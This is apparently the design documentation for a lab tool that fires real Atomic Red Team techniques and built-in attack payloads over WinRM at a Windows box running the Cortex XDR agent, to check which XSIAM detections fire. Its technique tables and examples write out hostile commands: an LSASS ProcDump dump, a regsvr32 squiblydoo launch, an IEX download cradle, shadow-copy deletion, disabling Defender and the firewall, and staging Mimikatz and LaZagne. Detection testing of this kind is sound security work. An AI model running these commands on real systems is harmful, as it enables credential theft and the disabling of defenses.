# XDR Attack Orchestration

**Type:** Coordinator / scenario (not a `generate_log` data-source module)
**Transport:** WinRM to the target box (pywinrm) + LogSim's existing network transports
**Status:** Phase 4 - 42 stories (41 Python + 1 YAML), 95 builtin payloads and 91 catalogued techniques, validated against a live Cortex-agent box. Stable counts exclude the pre-existing WIP (`lolbin_elevated_powershell`, `lolbin_svc_powershell`, their two `xdr_lolbin_highint*` stories and the `T1548` catalog row); including that WIP the registries hold 44 stories, 97 builtin payloads and 92 catalogued techniques.

Unlike every other module, this one does **not** fake telemetry. It triggers *real* [Atomic Red Team](https://github.com/redcanaryco/invoke-atomicredteam) techniques on a *real* Windows workstation running the **Cortex XDR agent** — so XSIAM's agent-bound **endpoint** behavioral analytics genuinely fire — while LogSim emits **synthetic network logs pinned to that same box's real host/user/IP** and timed around the real activity. XSIAM then stitches endpoint + network into one coherent incident. An XSIAM management-API key can flip the agent between alerting and blocking.

This closes the one gap synthetic feeds can't: the Cortex agent's own data model can only be driven by real endpoint activity.

- **Package:** `modules/xdr_orchestration/` (a package, not a generator — the loader only scans top-level `modules/*.py`, so nothing here is startable as a data source)
- **Reached only through** `WorkstationConnection` (`connection.py`) — the single, fail-closed path to the box
- **Registered** (once complete) as a scenario in `get_scenarios()`, so it flows through the existing run-tracking + transports unchanged

---

## Configuration — everything lives in `.env`

**You never edit `config.json` to point at a box.** All deployment-specific values are read from `.env` under fixed variable names; `config.json` holds only structural defaults and a dev-only stub identity.

### `.env` (the only file you touch)

| Variable | Required | Default | Purpose |
|---|---|---|---|
| `XDR_TARGET_HOST` | live box | — | Box IP or hostname |
| `XDR_TARGET_WINRM_USER` | live box | — | Local-admin username (no `DOMAIN\` prefix for a workgroup box) |
| `XDR_TARGET_WINRM_PASSWORD` | live box | — | Local-admin password |
| `XDR_TARGET_WINRM_PORT` | no | `5985` | WinRM port |
| `XDR_TARGET_WINRM_SCHEME` | no | `http` | `http` (5985) or `https` (5986) |
| `XDR_TARGET_WINRM_AUTH` | no | `ntlm` | `ntlm` \| `basic` \| `kerberos` |
| `XDR_TARGET_TRANSPORT` | no | `winrm` | Set to `stub` for no-box development (uses `config.json` `stub_identity`) |
| `XDR_TARGET_EGRESS_IP` | no | — | Org NAT/public IP that external-facing logs (Zscaler, perimeter FW) should carry; discovery only knows the internal IP |
| `XDR_TARGET_LABEL` | no | the host | Friendly name shown in the console's agent picker (e.g. `Prevent-policy box`) |
| `XDR_EMAIL_DOMAIN` | no | — | Derive user email when discovery can't (shared fallback for all agents) |
| `XDR_TARGET2_*`, `XDR_TARGET3_*`, … | no | — | **Additional agents.** A second/third box uses the same field names with a numeric prefix (`XDR_TARGET2_HOST`, `XDR_TARGET2_WINRM_USER`, …). See [Multiple agents](#multiple-agents--select-a-box-or-fan-out). |
| `XSIAM_API_BASE` / `XSIAM_API_KEY_ID` / `XSIAM_API_KEY` | read-back (optional) | — | Cortex `/public_api` **Standard** key. Powers the detection **scorecard + Re-score** (which expected alerts fired, endpoint↔network coalescence), the prevention probe + policy control (agent alert↔block), and the dashboard "XSIAM tenant" HEALTH rows. All three required together; the run itself works without them, but the scorecard then reports *unavailable*. Set them and the dashboard's Health screen turns green for the **XSIAM API · Public API credentials (read-back)** check. |

The variable *names* are defined once as `ENV_*` constants on `WorkstationConnection` in `connection.py`.

### `config.json` — structural only (no target values)

```json
"xdr_orchestration": {
  "connection": {
    "transport": "winrm",
    "stub_identity": {
      "username": "labuser", "hostname": "lab-wks01.corp.example",
      "ip": "192.168.0.60", "department": "Finance", "email": "labuser@corp.example"
    }
  },
  "xsiam": {
    "api_base_env_var": "XSIAM_API_BASE",
    "key_id_env_var": "XSIAM_API_KEY_ID",
    "key_env_var": "XSIAM_API_KEY"
  }
}
```

`transport` here is only a default — `XDR_TARGET_TRANSPORT` in `.env` overrides it. `stub_identity` is used only when transport is `stub`.

---

## Multiple agents — select a box, or fan out

More than one Cortex-agent box can be configured, so a run can target **one box, several, or all at once**. The headline use case: fire the **same** story at a **prevent-policy** box and an **alert-policy** box **at the same time** and compare what XSIAM does with the identical event on each.

**Configure** extra boxes in `.env` with a numeric prefix — agent 1 is the unsuffixed `XDR_TARGET_*` block (so a one-box `.env` is unchanged), agents 2.. are `XDR_TARGET2_*`, `XDR_TARGET3_*`, …:

```
XDR_TARGET_HOST=192.168.0.44
XDR_TARGET_WINRM_USER=eric
XDR_TARGET_WINRM_PASSWORD=•••••
XDR_TARGET_LABEL=Alert-policy box

XDR_TARGET2_HOST=192.168.0.55
XDR_TARGET2_WINRM_USER=eric
XDR_TARGET2_WINRM_PASSWORD=•••••
XDR_TARGET2_LABEL=Prevent-policy box
```

Each agent supports the full per-agent field set (`_WINRM_PORT/SCHEME/AUTH`, `_TRANSPORT`, `_EGRESS_IP`, `_EMAIL_DOMAIN`, `_LABEL`); the email domain also falls back to the shared global `XDR_EMAIL_DOMAIN`. The scan stops at the first unconfigured slot. Creds stay in `.env` only — `config.json` holds no box values. Changes are picked up on the next preflight/run, no restart needed.

**In the dashboard** (the **XDR Attack** screen), when more than one agent is configured:
- the **Preflight** panel gains an agent dropdown — preflight each box on its own;
- **Run a story** gains a **Boxes** checkbox row — check one or several, and **each checked box runs the story in parallel** as an independent run (its own preflight, discovered identity, synthetic-log seed, `run_id` and scorecard). Results render as one card per box.

**What this is — and isn't.** This is *N independent single-box runs started together* — the robust per-run path, reused. It is **not** a coordinated cross-host pivot (box A authenticating into box B): that is a separate, out-of-scope design captured in [Two-Agent Lateral Movement](xdr-two-agent-lateral-design.md).

**API:**
- `GET /api/attack/agents` → the configured agents (metadata only, never secrets): `{index, id, label, host, transport, configured}`.
- `GET /api/attack/health?agent=<id>` → preflight one agent (default: agent 1); the response also lists all agents.
- `POST /api/attack/run` with `{"agents": ["alert-policy-box", "prevent-policy-box"], ...}` → starts one run per agent and returns `runs: [{agent_id, label, run_id}]` (plus `run_id` = the first, for back-compat). Omit `agents` to run agent 1.


`WorkstationConnection.agent_descriptors(config)` lists the agents and `connection_for(config, agent_id)` builds a selected one; `run_story` / `run_story_id` accept a `connection=` to target it, and stamp `summary["agent"]`.

### Windows Firewall

The console connects to the box on one port: WinRM, TCP 5985, inbound from the console's
address. Everything else the box does is outbound.

The installer adds a **LogSim WinRM (scoped)** rule that allows TCP 5985 from the console's
address on Domain, Private and Public networks, and the self-heal task puts it back if it's
removed. The console is still blocked when:

| Cause | Fix |
|---|---|
| The box sees the console at another address (a second network card, NAT, a VPN) | Before running the script, set `$ConsoleIP` at its top to the address the box sees |
| WinRM over HTTPS (`XDR_TARGET_WINRM_SCHEME=https`) | Create the HTTPS listener, then rerun the script with `-Refresh`. It adds 5986 to the rule once a listener exists |
| Group Policy manages the firewall and ignores local rules | Add the rule below to the GPO |
| The Cortex agent's host firewall profile blocks inbound | Allow TCP 5985 from the console in the box's host firewall profile in Cortex |

The same rule by hand, run elevated on the box (`-Uninstall` removes it):

```powershell
New-NetFirewallRule -DisplayName 'LogSim WinRM (scoped)' -Direction Inbound -Protocol TCP -LocalPort 5985 -RemoteAddress <console IP> -Profile Any -Action Allow
```

Check it from the console machine. `TcpTestSucceeded` should be `True`:

```powershell
Test-NetConnection <box> -Port 5985
```

On a dedicated lab box you can turn Windows Firewall off instead. Group Policy may turn it
back on, and this doesn't affect the Cortex host firewall:

```powershell
Set-NetFirewallProfile -Profile Domain,Private,Public -Enabled False
```

Windows Firewall allows all outbound traffic by default. If outbound is restricted, the box
needs:

| Destination | Used by |
|---|---|
| The console's URL | The installer and self-heal task: the provisioning list and readiness reports |
| `www.powershellgallery.com`, `github.com`, `raw.githubusercontent.com`, and their download hosts | Installing Atomic Red Team, its tests, Mimikatz and LaZagne |
| `live.sysinternals.com` (443) | ProcDump |
| `downloads.sourceforge.net` (443) | Process Hacker |
| `wildfire.paloaltonetworks.com` (80) | `xdr_wildfire`, at run time |

The installer's last step reports whether the box can reach Sysinternals and WildFire.

Before any run, **preflight** checks the `.env` settings, WinRM sign-in, the box's identity,
Atomic Red Team and the agent's `cyserver` service. Nothing fires unless it passes.


---

## Preflight (fail-closed health gate)

The orchestrator refuses to fire any technique unless `WorkstationConnection.preflight()` passes. Phase-1 checks:

| Check | What it verifies |
|---|---|
| **.env target settings** | `XDR_TARGET_HOST`, `XDR_TARGET_WINRM_USER` and `XDR_TARGET_WINRM_PASSWORD` are set, are not the `.env.example` placeholders, and the host looks like an IP or hostname. Shows the host and user it found; the password is only reported as set. Blocking. |
| **.env XSIAM read-back** | `XSIAM_API_BASE`, `XSIAM_API_KEY_ID` and `XSIAM_API_KEY` are all set (the scorecard needs them). Never blocks: SKIP when absent or incomplete. |
| **WinRM reachable + auth** | TCP to the port is open, then a `whoami` round-trips under the configured credentials |
| **Identity discovery** | The live box reports a logged-in user + hostname + primary IPv4 (the triad the synthetic logs will carry) |
| **Atomic present** | `Invoke-AtomicTest` is importable on the target |
| **Cortex agent healthy** | The `cyserver` service is installed and Running (else no endpoint telemetry) |
| **XSIAM API reachable** | Only when policy control is requested for the run (needs `XSIAM_API_*`; the read-back scorecard uses the same key) |

### Run it

```bash
# Live box (reads .env):
python _local_validation/xdr_preflight_check.py

# No-box dev (uses config.json stub_identity):
python _local_validation/xdr_preflight_check.py --stub

# Machine-readable:
python _local_validation/xdr_preflight_check.py --json
```

Exit code is `0` only when preflight is GREEN, so the harness doubles as a gate. Example live output:

```
Preflight: RED — orchestrator will refuse to fire
  ✓ WinRM reachable + auth: PASS — authenticated as lab-wks01\labuser
  ✓ Identity discovery: PASS — user=labuser host=lab-wks01 ip=192.0.2.44
  ✗ Atomic present: FAIL — Invoke-AtomicTest not importable — install Invoke-AtomicRedTeam
  ✓ Cortex agent healthy: PASS — cyserver service Running
```

---

## Preparing a box

WinRM must be enabled and Atomic installed before preflight goes green. A console-generated **Kickstarter** will automate this (planned); until then:

1. **Enable WinRM** — copy `docs/enable-winrm-on-box.ps1` to the box and run it **elevated**. It turns on WinRM, scopes the firewall rule to the LogSim console IP (edit `$ConsoleIP` — for a VMware VM use the VMnet host adapter IP), and sets `LocalAccountTokenFilterPolicy=1` so a local admin gets a full token remotely (needed for admin-level Atomic tests). It ships with rollback notes.
2. **Install Atomic** — run `docs/install-atomic-on-box.ps1` (elevated on the box, or over WinRM from the console). It is **fully non-interactive**: it pre-installs the **NuGet provider**, **trusts PSGallery**, and pre-satisfies `powershell-yaml` so `Install-AtomicRedTeam` never stops on the "NuGet provider is required" / "Untrusted repository" approvals that otherwise block automation (and silently fail over WinRM). It then installs Invoke-AtomicRedTeam + the atomics and verifies `Invoke-AtomicTest` resolves. Idempotent.
   > **Cortex will quarantine the drops** unless you first allow-list the Atomic paths (or set the endpoint's prevention profiles to Report mode) — see [Cortex prevention & Atomic drops](#cortex-prevention--atomic-drops) below.
3. **Verify the Cortex agent** is installed and `cyserver` is Running.

### Cortex prevention & Atomic drops

Cortex XDR's malware/WildFire and Behavioral Threat Protection will flag or quarantine Atomic payloads as they land. To let the files drop **while preserving the endpoint alerts this module depends on**, prefer **Report (alert-only) mode over Disabled**:

- **Path allow-list** (surgical) — in **Endpoints → Policy Management → Prevention → Profiles**, add the Atomic locations to the Malware profile allow-list: `C:\AtomicRedTeam\`, `C:\Users\<user>\AppData\Local\Temp\`, and the `...\WindowsPowerShell\Modules\invoke-atomicredteam\` path. Everything outside those paths still protects/alerts.
- **Report-mode endpoint group** (for actual runs) — put the target in its own group with Malware / Exploit / BTP profiles set to **Report**, so techniques execute and real alerts still fire for XSIAM to correlate.
- If a specific payload is quarantined by hash even with the path allow-list, add a **hash allow-list** entry or drop that technique from the story.

> Fully disabling prevention removes the endpoint telemetry that is the whole point of this module. Automating this alert↔block flip via `/public_api` is the planned job of `xsiam_client.py` (verify the tenant's actual policy-API surface before coding against it).

> **Lab-only, security-sensitive tooling.** Use a dedicated, authorized demo box. Curate techniques to non-destructive, cleanup-capable Atomics.

---

## Identity discovery → synthetic-log seed

`connection.discover_identity()` queries the live box and returns the ground-truth triad (logged-in user, hostname/FQDN, primary IPv4) in the same shape `session_utils.get_user_by_name` yields. Those discovered facts seed **all** synthetic generation — bypassing `session_utils` randomization — so the project works on anyone's box with zero renaming. `.env` overrides (`XDR_TARGET_EGRESS_IP`, `XDR_EMAIL_DOMAIN`) win over discovery. Discovery yields the box's **internal** IP (correct for internal firewall/DNS logs); external-facing logs need the org's NAT/egress IP via `XDR_TARGET_EGRESS_IP`.

---

## Dashboard (the "XDR Attack" screen)

The dashboard has its own **XDR Attack** screen, under **Simulate** in the sidebar. It surfaces:

- **Preflight** — live per-check pass/fail and the discovered `user`/`host`/`ip` the run will carry (fail-closed gate). Backed by `GET /api/v1/attack/health`. Each check re-reads the `XDR_*` and `XSIAM_API_*` values from `.env`, so a fix there shows up on the next **Check again** without restarting the dashboard.
- **Run a story** — pick a story, optional **dry-run** (no techniques fired; synthetic logs only), and fire a small isolated run. Backed by `POST /api/v1/attack/run` → poll `GET /api/v1/attack/runs/<id>` for technique results + emitted manifest.
- **Workstation installer** — downloads the Kickstarter `.ps1` (`GET /api/v1/attack/kickstarter`).

Stories (also registered as CLI scenarios 24/25/26):

| id | Scenario | Arc |
|---|---|---|
| `xdr_quick` | 25 | recon (T1033) + one aligned DNS/web C2 beacon — fast, small footprint |
| `xdr_reference` | 24 | full kill-chain: 7-technique discovery sweep (T1082/T1016/T1033/T1057/T1049/T1087.001/T1518.001) → C2 (DNS beacon + DNS tunnel + web C2) → persistence ×2 (T1547.001 Run key + T1053.005 Scheduled Task), both cleaned up |
| `xdr_intrusion` | 26 | credential-theft "smash-and-grab" — deliberately AVOIDS discovery to broaden XDR's detection view: LOLBin ingress (T1105-13 MpCmdRun) → OS credential dumping (T1003.001-2 comsvcs LSASS MiniDump) → credentials-in-files (T1552.001-4 findstr) → indicator removal (T1070.004-6 file deletion) → local data staging (T1074.001-3 Compress-Archive) → HTTP exfil (T1048.003-4), with aligned web download / web-exfil / DNS-tunnel / perimeter-firewall egress |

Every technique is non-destructive and cleanup-capable (test numbers validated live via `-ShowDetails`). The `xdr_intrusion` story uses the `Step.prereqs` hook to stage a technique's target (e.g. the file T1070.004 deletes) with `-GetPrereqs` before firing.

**`xdr_recon`** (a dashboard story — runnable from the story picker, not a numbered CLI scenario) breaks the `xdr_reference` discovery sweep out as a standalone, fire-on-demand recon stage: the same seven read-only techniques (T1082 systeminfo / T1016 ipconfig·arp·route / T1033 whoami / T1057 tasklist / T1049 netstat / T1087.001 net user / T1518.001 AV·EDR discovery), with the netstat step paired to a synthetic internal SMB share-enumeration + port scan from the box (and its default PAN NGFW rendering). Non-destructive, read-only, nothing to clean up. These rarely alert alone — hence no `expected_alerts` — but they build the behavioural picture and the correlation volume the analytics key on, and the arc stitches to the one discovered identity like every other story.

### WildFire stage (`xdr_wildfire`)

The Atomic tests exercise behaviour. This story exercises the agent's **malware module** with a real WildFire verdict. It uses a **builtin payload** (`payloads.py`): a fixed, reviewed PowerShell script run over the same WinRM channel as the Atomic tests. It is selected with:

```yaml
technique: {id: T1204.002, executor: builtin, payload: wildfire_pe}
```

The `wildfire_pe` payload:

1. Downloads Palo Alto's WildFire test PE from `http://wildfire.paloaltonetworks.com/publicapi/test/pe`. This is the non-SSL URL; the WildFire API's `/test` resource needs no API key.
2. Saves it as `C:\Users\Public\Downloads\wildfire-test-pe-file-<run tag>.exe`. That folder is deliberately **outside** the Atomic allow-list paths (`C:\AtomicRedTeam\`, `AppData\Local\Temp\`); a file inside them would never be scanned.
3. Hashes the file and runs it. It then reports whether the agent blocked execution or quarantined the file. Either counts as success: that is the detection.
4. **Leaves the file on disk.** Each run instead deletes earlier runs' test files before downloading, so at most one test file is ever on the box. An unknown hash is allowed to run while the agent uploads it to WildFire in the background. On 2026-11-18, a cleanup that deleted the file 15 seconds after it ran left the agent with FILE_WRITE and PROCESS_START events but no verdict, and no alert.

Every download has a different SHA-256 and the verdict is always malware. Each run is therefore a never-seen sample: the agent finds no cached verdict, WildFire analyses it, and the malware verdict raises the agent's WildFire alert. Allow about 5 minutes. Cortex lists "Cortex XDR agent generates WildFire malware issues" among its onboarding health checks, using this test file.

The step's matching Zscaler `sandbox_threat` record is built from the payload's real result: the same file name, SHA-256 and URL. It is recorded as **Allowed** with a malicious sandbox verdict, because the file did reach the box.

**Confirmed on 2026-11-18:** about 10 minutes after the run, the agent raised **`WildFire Malware`**: source `XDR Agent`, severity high, action `Detected (Post Detected)`. It landed in the run's single case, and the scorecard scored the T1204.002 row 1/1. The agent allowed the never-seen hash to run and alerted once WildFire returned the malware verdict.

The box needs outbound HTTP to `wildfire.paloaltonetworks.com`. Builtin steps install no Atomic prereqs; the Kickstarter skips them.

### Behaviour stages (`xdr_procdump`, `xdr_squiblydoo`, `xdr_shadow_delete`, `xdr_cradle`, `xdr_encoded`, `xdr_tamper`)

More **builtin-payload** stories, each a short arc (orient with `whoami`, then one high-signal behaviour). They are endpoint-only — the detection is the behaviour on the box, so there is no synthetic network half — and each drops any files outside the Atomic allow-list paths, like `wildfire_pe`. None installs an Atomic prereq. (The one exception is `xdr_cradle` in its optional `http(s)`-url mode, which adds a synthetic perimeter egress half; see below.)

| id | Technique | What the payload does | Why it fires |
|---|---|---|---|
| `xdr_procdump` | T1003.001 — LSASS Memory | Downloads Sysinternals **ProcDump** to `C:\Users\Public\Downloads` and runs `procdump -accepteula -ma lsass.exe`. The dump (LSASS memory) is deleted immediately; the tool is cleaned up after. | Credential Gathering / LSASS access on a **Microsoft-signed** tool — proves the behavioral detection, not a file signature. Complements the comsvcs.dll MiniDump in `xdr_intrusion`/`xdr_lateral`. |
| `xdr_squiblydoo` | T1218.010 — Regsvr32 | Stages a benign local COM scriptlet and runs `regsvr32 /s /n /u /i:<sct> scrobj.dll`; the scriptlet spawns `cmd.exe` to write a marker. Scriptlet + marker cleaned up after. | Behavioral Threat Protection: regsvr32 proxy-executing script and spawning a child. A **local** scriptlet is used (no fetch) so the stage is self-contained. |
| `xdr_shadow_delete` | T1490 — Inhibit System Recovery | Creates its own shadow copy, verifies the count went up, then runs `vssadmin delete shadows /all /quiet` (net-zero: only the copy it just made is removed). The created ID is recorded in `logsim-<tag>-vss.json` for cleanup. If copies already exist it falls back to `delete shadows /shadow={own-id}` and reports `safe_mode` instead. | Ransomware-prep behaviour the agent flags and usually **prevents**. The detector keys on `delete shadows /all`; deleting a random/non-existent ID raised **no alert** on 2026-12-03, so the payload creates what it deletes and leaves the box as it found it. |
| `xdr_cradle` | T1059.001 — PowerShell | Stages a tiny local marker-writing `.ps1`, then launches a **child `powershell.exe`** whose command line is the canonical cradle `IEX (New-Object Net.WebClient).DownloadString('<url>')`. `.ps1` + marker cleaned up after. | PowerShell command-line / script-block analytics key on `System.Net.WebClient` + `DownloadString` + `Invoke-Expression` — the **command-line shape**, not what runs. **Benign + self-contained by default**: the URL is a `file://` pointing at the staged marker script, so no bytes leave the box and IEX only runs our own marker write. Run as a visible child process **deliberately** — not via the base64/certutil delivery that hides legit scripts (§ transport) — so the agent sees the artifact. Pass an `http(s)` `url` per run (`run_story(..., cradle_url=…)`) for a true-egress cradle (fetches + IEXes whatever that URL serves — point it only at trusted content; no marker then). **Only in that mode** the step also emits a synthetic perimeter half — a Zscaler web-proxy record naming the exact fetched URL/host plus the firewall egress fan-out (and the default PAN NGFW rendering), all pinned to that URL's host — so the scorecard shows a **network**-sourced detection alongside the endpoint one. A `file://` run emits none of it, and the scorecard scores only what was actually emitted (`summary["network_emitted"]`), so the common path never reads as a network miss. |
| `xdr_encoded` | T1027.010 — Command Obfuscation | Builds a benign inner command (marker write + `Write-Host`), base64-encodes its UTF-16LE bytes on the box, and launches a **child `powershell.exe -EncodedCommand <base64>`**. Marker cleaned up after. | The near-universal "suspicious / encoded PowerShell" heuristic keys on the `-EncodedCommand`/`-enc` flag carrying a base64 blob on a powershell command line. **Benign**: the decoded command only writes a marker and prints a line (verified to contain no `IEX`/download/destructive verbs). Run as a visible child **deliberately** — the base64/certutil delivery exists to *avoid* this very alert, so here it is inverted. |
| `xdr_tamper` | T1562.001 — Impair Defenses | `Set-MpPreference -DisableRealtimeMonitoring $true` + `Add-MpPreference -ExclusionPath`, then **reverts both immediately**; cleanup re-asserts the revert. | The Defender-tamper BIOC fires on the attempt; protection is left **ON**. **Reversible by design.** Reuses the `disable_defender` payload from the `xdr_evasion` chain, broken out as a one-shot. If **Tamper Protection** is enabled the disable is blocked — itself the detection. |

Each payload's `judge` counts success as "the behaviour reached the box" — whether the agent let it complete (Report mode) or blocked it (prevention); only a payload that could not run at all (e.g. a failed ProcDump download, or a cradle that could not stage its local script) is a failure. The expected endpoint alert names in `TECHNIQUE_CATALOG` for T1218.010, T1490, T1059.001 and T1027.010 are **best-effort** and should be tuned against the tenant after the first run (the names the agent actually raises show up under "Also fired for this run"); T1003.001 reuses the confirmed credential-dumping names.

### Scenario chains (P4)

Four multi-step **scenario** stories recombine the builtin palette (all self-contained, non-destructive, cleanup-capable — no Atomic prereq downloads):

| id | Chain | New builtin techniques |
|---|---|---|
| `xdr_ransomware` | same-root chain: loopback `certutil_urlcache` → hash-verified `staged_exec` → ProcDump LSASS dump → **sustained firewall disable** → **shadow-copy deletion** → **sustained recovery disable** → **VSS service stop** → **mass-encryption simulation** + ransom note, paired with synthetic leak-exfil network (`ransom-leak-drop.top`) | T1486 `ransomware_sim` (scratch dir only), T1489 `backup_service_stop`, reuses T1490/T1562.004/T1003.001/T1105/T1204.002 |
| `xdr_cred_theft` | LOLBin ingress → **Mimikatz** → **SAM/SYSTEM/SECURITY hive dump** → **LaZagne** → HTTP exfil (aligned synthetic net) | T1003.001 `mimikatz`, T1003.002 `sam_hive_dump`, T1555 `lazagne` |
| `xdr_evasion` | **Squiblydoo** → **mshta** → **MSBuild inline task** → **disable Defender** (reverted) → **clear event log** | T1218.005 `mshta_proxy`, T1127.001 `msbuild_inline`, T1562.001 `disable_defender`, T1070.001 `clear_event_log` |
| `xdr_persistence_sweep` | Run key → scheduled task (Atomic) → **new service** → **WMI event subscription** → **Startup-folder .lnk** | T1543.003 `new_service`, T1546.003 `wmi_subscription`, T1547.001 `startup_folder` |

Non-destructive by design: `ransomware_sim` only rewrites files it creates in a scratch dir and drops a clearly-labelled simulation note; `sam_hive_dump` deletes the hives immediately; `disable_defender` reverts real-time protection and removes its exclusion; `clear_event_log` clears a custom `LogSim-<tag>` log, not Security; every persistence foothold is removed in cleanup.

**Mimikatz and LaZagne** are staged by the Kickstarter (`EXTRA_TOOLS`, GitHub "latest" asset URLs) and run from the staged copy. The agent may quarantine them on download — that's itself a detection — in which case those steps report "not staged" and the LOLBin `sam_hive_dump` still fires. All P4 `expected_alerts` are **best-effort**; tune them against the tenant after the first run.

### Same-root chain steps (one PowerShell root)

A story step can declare a `chain:` of builtin actions instead of a single technique. This is different from the Scenario chains above, whose steps each get a fresh `powershell.exe`: every action in a chain step is composed into **one** PowerShell script and executed by **one** root `powershell.exe`, so all processes the actions spawn share one causal root in Cortex XDR.

`get_same_root_chain_story()` (story id `xdr_same_root_chain`) runs `masquerade_copy` (T1036.005) -> `certutil_decode` (T1140) -> `csc_compile` (T1027.004) under one root. `executor.compose_builtin_chain_script()` concatenates the reviewed payload scripts, each inside its own child script block (`& { ... }`) of the same process, captures each action's JSON output separately, and emits one combined compact JSON line. `WinRMAtomicExecutor.run_builtin_chain()` parses that line into one `ExecResult` per action, preserving each action's `outputs` for gated network events.

Two more stories exercise the chain-native activities from Tranche 7 below in the same one-root model: `get_persistence_chain_story()` (`xdr_persistence_chain`) chains `registry_run_key` (T1547.001) -> `powershell_profile_persist` (T1546.013) -> `netsh_helper_dll` (T1546.007) -> `root_ca_install` (T1553.004), and `get_uac_fodhelper_story()` (`xdr_uac_fodhelper`) runs the standalone `fodhelper_uac_bypass` payload (T1548.002). Every action reports explicit outcome fields, and the chain step's cleanup reverts each action's artifacts.

Two further chain stories exercise stateful hand-off, concurrency, repeated payload isolation and sustained tamper windows:

- `xdr_chain_handoff_exec` (`get_handoff_exec_chain_story`) repeats `certutil_urlcache` (T1105) -> `staged_exec` (T1204.002) twice. Action 1 downloads a benign `.cmd` from a **loopback-only** HTTP server (no external URL), verifies its SHA-256, and reports `path` / `sha256` / `marker`; action 2 consumes those outputs through hand-off refs, verifies the hash, and executes that exact file. Actions 3-4 repeat the same two payloads with distinct per-action tags so artifacts stay isolated; cleanup removes all files/markers and resolves the same refs.
- `xdr_chain_overlap_tamper` (`get_overlap_tamper_chain_story`) disables firewall profiles (held until cleanup), starts `pktmon_capture` (T1040) as a **background** same-process runspace so its 6 s capture overlaps `forced_auth_scf` (T1187) and the event-channel/audit-policy tamper actions, then restores each target's captured original state in cleanup.

**Stateful hand-off.** A chain action's `params` may reference an output field of an earlier action using `{"from": 1, "output": "path"}` or `handoff(1, "path")`. The composed script keeps each action's parsed JSON in `$__logsim_state` and resolves references at runtime through `$__logsim_ref`; cleanup and dry-run resolve the same references in Python from the execute outputs (so cleanup addresses the exact artifact the action produced). Validation rejects forward/self references, invalid action numbers, unsafe output names, references to/from background actions, and hand-off use for `tag` or `url`.

**Concurrent telemetry.** Set `background=True` on `ChainAction` (or `chain_action(..., background=True)`, or `background: true` in YAML) to start an action in a same-process `[powershell]::Create()` runspace and continue with the next chain action immediately. Background jobs are joined before the final compact JSON result is emitted, with a 180 s guard (`_BACKGROUND_TIMEOUT_MS`) that stops a hung runspace; cleanup always runs sequentially. Background actions cannot consume hand-off references, and their outputs are only available after join.

**Sustained tamper window.** In a chain the orchestrator marks every action with internal `__logsim_chain`. `firewall_disable`, `event_channel_disable`, `auditpol_disable`, `bcdedit_recovery` and `backup_service_stop` capture the original state into `logsim-<tag>-*.state.json` (firewall / event-channel / auditpol / bcdedit / backup-service), apply the change, and defer restoring it until cleanup (cleanup restores the captured state idempotently and removes the state file). Standalone they keep the previous immediate-revert behavior; `sustain: true` opts into deferral outside a chain and `sustain: false` opts out inside one.

**Per-action artifact isolation.** When the same payload repeats in a chain and an action does not set an explicit `tag`, the orchestrator derives `run_tag[:16 - len(suffix)] + f"s{step}a{action}"` (always matching `^[a-z0-9]{1,16}$`). An explicit `tag` param still wins. This keeps derived keys, files, markers and cleanup paths distinct per action.

**Chain payloads.** `certutil_urlcache` is now local-only: it serves a benign `.cmd` from an in-process loopback HTTP server and runs `certutil -urlcache -f` against `http://127.0.0.1:<port>/...` (no `example.com` or external dependency), reports `path`, `sha256`, `expected_sha256`, `hash_match`, `bytes`, `served`, `url`, `marker`, and cleans `.cmd`/legacy `.txt`/marker. `staged_exec` takes hand-off `path`, expected `sha256` and optional `marker`, verifies the hash, executes `.cmd`/`.bat` via `cmd /c`, `.ps1` via `powershell -File`, or the file directly, reports `executed` / `exit_code` / `marker_created`, and removes its marker in cleanup. Both register in `ACTIVITY_PAYLOADS` with explicit outcome JSON and judges.

Authoring (Python):

```python
Step(
    "Defense Evasion - same-root chain",
    chain=[
        chain_action("T1036.005", "masquerade_copy", "masquerade", cleanup=True),
        chain_action("T1140", "certutil_decode", cleanup=True),
        chain_action("T1027.004", "csc_compile", cleanup=True),
    ],
    cleanup=True,
)
```

YAML:

```yaml
steps:
  - narrative: "same-root chain: masquerade -> certutil decode -> csc compile"
    cleanup: true
    chain:
      - {id: T1036.005, payload: masquerade_copy, cleanup: true}
      - {id: T1140, payload: certutil_decode, cleanup: true}
      - {id: T1027.004, payload: csc_compile, cleanup: true}
```

- Chain actions must use `executor: builtin` and a reviewed payload from `PAYLOADS`. `validate.py` checks every action's technique id, payload, params, hand-off refs and network events. A chain step must not also declare a step-level `technique` or step-level `network`; declare network events on the action so they align with that action's outputs.
- `ChainAction.cleanup` cleans up that action. `Step.cleanup: true` cleans up every action in the chain; cleanup is composed the same way, resolves hand-off refs from execute outputs, and its results are recorded alongside execute results.
- Each action produces its own execute `ExecResult` and ledger technique row. The scorecard creates endpoint expectations per action and filters network expectations per action using `summary["network_emitted"]["<step>.<action>"]` (the step-level aggregate is also recorded), so a gated-off event on one action is never scored as a miss.
- Offline check (no box): `python _local_validation/xdr_chain_check.py` (covers hand-off validation/scripts, background concurrency, sustained tamper/cleanup, per-action tags, the new stories, cleanup JSON and dry-run orchestration).

### Advanced activity payloads (`activities.py`)

The original twenty-five further payloads live in `modules/xdr_orchestration/activities.py` and register into the same `PAYLOADS` registry as the ones above (later tranches add more to the same file, below; the executor and validator cannot tell them apart). They exist because the agent's strongest detections are behavioural, and the earlier stories covered only a slice of the techniques Cortex keys on. Five dashboard stories group the original set by intent:

| id | Category | Payloads (technique) |
|---|---|---|
| `xdr_exec_lolbins` | Execution | `cmstp_inf` (T1218.003), `rundll32_shellexec` (T1218.011), `wmic_xsl` (T1220), `certutil_decode` (T1140), `csc_compile` (T1027.004), `cscript_vbs` (T1059.005) |
| `xdr_cred_access` | Credential Access | `remote_thread_inject` (T1055), `cred_store_enum` (T1555.004), `keyboard_hook` (T1056.001) |
| `xdr_persist_vectors` | Persistence | `ifeo_debugger` (T1546.012), `accessibility_backdoor` (T1546.008), `active_setup` (T1547.014), `com_hijack` (T1546.015) |
| `xdr_evasion2` | Defense Evasion | `firewall_disable` (T1562.004), `event_channel_disable` (T1562.002), `acl_everyone_full` (T1222.001), `timestomp` (T1070.006), `ads_hidden` (T1564.004), `motw_remove` (T1553.005) |
| `xdr_collect_impact` | Collection / Impact | `screen_capture` (T1113), `port_scan` (T1046), `forced_auth_scf` (T1187), `dcom_mmc20` (T1021.003), `portproxy` (T1090.001), `wallpaper_deface` (T1491.001) |

